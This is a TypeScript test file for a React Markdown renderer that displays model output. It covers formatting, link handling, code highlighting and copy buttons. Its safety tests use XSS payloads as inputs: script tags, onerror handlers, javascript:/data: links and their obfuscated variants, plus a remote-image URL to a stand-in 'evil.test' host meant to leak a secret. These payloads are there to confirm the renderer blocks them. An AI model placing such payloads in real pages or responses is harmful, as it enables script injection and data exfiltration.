import { afterEach, describe, expect, it, vi } from "vitest";
import { render, screen, waitFor, cleanup } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { Markdown } from "./markdown";
import { safeUrl } from "./safeUrl";

// jsdom has no Blob.stream(), which shiki's inlined WASM engine needs, so the
// component is tested against a stand-in highlighter. The real engine is
// covered in shikiTokens.test.ts (Node environment).
const highlight = vi.hoisted(() => ({ calls: 0 }));
vi.mock("shiki/bundle/web", () => ({
  codeToTokens: async (_code: string, opts: { lang: string }) => {
    highlight.calls++;
    if (opts.lang === "notalanguage") throw new Error("Language is not included in this bundle");
    return {
      tokens: [
        [
          { content: "const", htmlStyle: { "--shiki-light": "#d73a49", "--shiki-dark": "#f97583" } },
          { content: " a = 1;", htmlStyle: { "--shiki-light": "#24292e", "--shiki-dark": "#e1e4e8" } },
        ],
      ],
    };
  },
}));

afterEach(() => {
  cleanup();
  highlight.calls = 0;
});

const md = (content: string, streaming = false) =>
  render(<Markdown content={content} streaming={streaming} />).container;

describe("Markdown rendering", () => {
  it("renders bold and italic instead of raw asterisks", () => {
    const c = md("This is **bold text** and *italic*.");
    expect(c.querySelector("strong")?.textContent).toBe("bold text");
    expect(c.querySelector("em")?.textContent).toBe("italic");
    expect(c.textContent).not.toContain("**");
  });

  it("renders headings, ordered, unordered and nested lists", () => {
    const c = md("# Title\n\n## Sub\n\n1. one\n2. two\n   - nested a\n   - nested b\n\n- bullet");
    expect(c.querySelector("h2")?.textContent).toBe("Title");
    expect(c.querySelector("h3")?.textContent).toBe("Sub");
    expect(c.querySelectorAll("ol > li")).toHaveLength(2);
    expect(c.querySelectorAll("ol li ul li")).toHaveLength(2);
    expect(c.querySelectorAll("ul > li").length).toBeGreaterThanOrEqual(3);
  });

  it("renders GFM tables inside a scrollable region", () => {
    const c = md("| A | B |\n|---|---|\n| 1 | 2 |\n| 3 | 4 |");
    expect(c.querySelectorAll("th")).toHaveLength(2);
    expect(c.querySelectorAll("tbody tr")).toHaveLength(2);
    expect(screen.getByRole("region", { name: "Table" })).toHaveClass("overflow-x-auto");
  });

  it("renders blockquotes and inline code", () => {
    const c = md("> quoted\n\nUse `npm ci` here.");
    expect(c.querySelector("blockquote")?.textContent).toContain("quoted");
    expect(c.querySelector("p code")?.textContent).toBe("npm ci");
  });

  it("gives every block automatic text direction so Arabic renders right-to-left", () => {
    const c = md("مرحبا بالعالم\n\n- بند أول");
    expect(c.querySelector("p")).toHaveAttribute("dir", "auto");
    expect(c.querySelector("li")).toHaveAttribute("dir", "auto");
  });
});

describe("Markdown safety", () => {
  it("does not interpret raw HTML from the model", () => {
    const c = md('<script>window.hacked=1</script><img src=x onerror="window.hacked=1"><b>x</b> <iframe src="https://evil"></iframe>');
    expect(c.querySelector("script, iframe, img, b")).toBeNull();
    expect((window as unknown as { hacked?: number }).hacked).toBeUndefined();
  });

  it("drops dangerous link schemes but keeps the link text", () => {
    const c = md("[a](javascript:alert(1)) [b](data:text/html;base64,AAAA) [c](vbscript:x) [d](/internal) [e](//evil.test)");
    expect(c.querySelectorAll("a")).toHaveLength(0);
    expect(c.textContent).toContain("a");
    expect(c.textContent).toContain("e");
  });

  it("opens http(s) links safely in a new tab", () => {
    const c = md("[site](https://example.com/page) and <https://example.org>");
    const links = [...c.querySelectorAll("a")];
    expect(links).toHaveLength(2);
    for (const a of links) {
      expect(a).toHaveAttribute("target", "_blank");
      expect(a.getAttribute("rel")).toContain("noopener");
      expect(a.getAttribute("rel")).toContain("noreferrer");
    }
  });

  it("never loads remote images (data-exfiltration vector); shows alt text instead", () => {
    const c = md("![secret chart](https://evil.test/leak?d=SECRET)");
    expect(c.querySelector("img")).toBeNull();
    expect(c.textContent).toContain("[secret chart]");
    expect(c.innerHTML).not.toContain("evil.test");
  });
});

describe("safeUrl", () => {
  it.each([
    ["https://example.com/a?b=1", "https://example.com/a?b=1"],
    ["http://example.com", "http://example.com/"],
    ["mailto:a@b.co", "mailto:a@b.co"],
    ["javascript:alert(1)", ""],
    ["JaVaScRiPt:alert(1)", ""],
    ["java\tscript:alert(1)", ""],
    [" https://x.test", ""],
    ["data:text/html,hi", ""],
    ["/relative", ""],
    ["//evil.test", ""],
    ["", ""],
    [undefined, ""],
  ])("%s → %s", (input, out) => expect(safeUrl(input as string)).toBe(out));
});

describe("code blocks", () => {
  it("renders fenced code verbatim with a language label", () => {
    const c = md("```ts\nconst x = 1;\nconsole.log(x);\n```", true);
    expect(c.querySelector("pre code")?.textContent).toBe("const x = 1;\nconsole.log(x);");
    expect(screen.getByText("ts")).toBeInTheDocument();
  });

  it("copy button copies exactly the code of that block", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, "clipboard", { value: { writeText }, configurable: true });
    md("```js\nlet a = 1;\n```\n\ntext\n\n```py\nprint('b')\n```", true);
    const buttons = screen.getAllByRole("button", { name: "Copy code" });
    expect(buttons).toHaveLength(2);
    await userEvent.click(buttons[1]);
    expect(writeText).toHaveBeenCalledWith("print('b')");
    expect(await screen.findByRole("button", { name: "Code copied" })).toBeInTheDocument();
  });

  it("falls back to execCommand when the Clipboard API is unavailable", async () => {
    Object.defineProperty(navigator, "clipboard", { value: undefined, configurable: true });
    const exec = vi.fn().mockReturnValue(true);
    (document as unknown as { execCommand: unknown }).execCommand = exec;
    md("```\nplain\n```", true);
    await userEvent.click(screen.getByRole("button", { name: "Copy code" }));
    expect(exec).toHaveBeenCalledWith("copy");
    expect(await screen.findByRole("button", { name: "Code copied" })).toBeInTheDocument();
  });

  it("highlights lazily once streaming has finished, rendering tokens as text (no HTML injection)", async () => {
    const c = md("```js\nconst a = 1;\n```", false);
    await waitFor(() => expect(c.querySelectorAll("pre code span span")).toHaveLength(2));
    const first = c.querySelector("pre code span span") as HTMLElement;
    expect(first.style.getPropertyValue("--shiki-light")).toBe("#d73a49");
    expect(c.querySelector("pre code")?.textContent).toBe("const a = 1;");
  });

  it("falls back to plain text when the language is unknown", async () => {
    const c = md("```notalanguage\nhello\n```", false);
    await waitFor(() => expect(highlight.calls).toBe(1));
    expect(c.querySelectorAll("pre code span span")).toHaveLength(0);
    expect(c.querySelector("pre code")?.textContent).toBe("hello");
  });

  it("does not load or run the highlighter while streaming, or for blocks without a language", async () => {
    md("```js\nconst a = 1;\n```", true);
    md("```\nno lang\n```", false);
    await new Promise((r) => setTimeout(r, 100));
    expect(highlight.calls).toBe(0);
  });
});
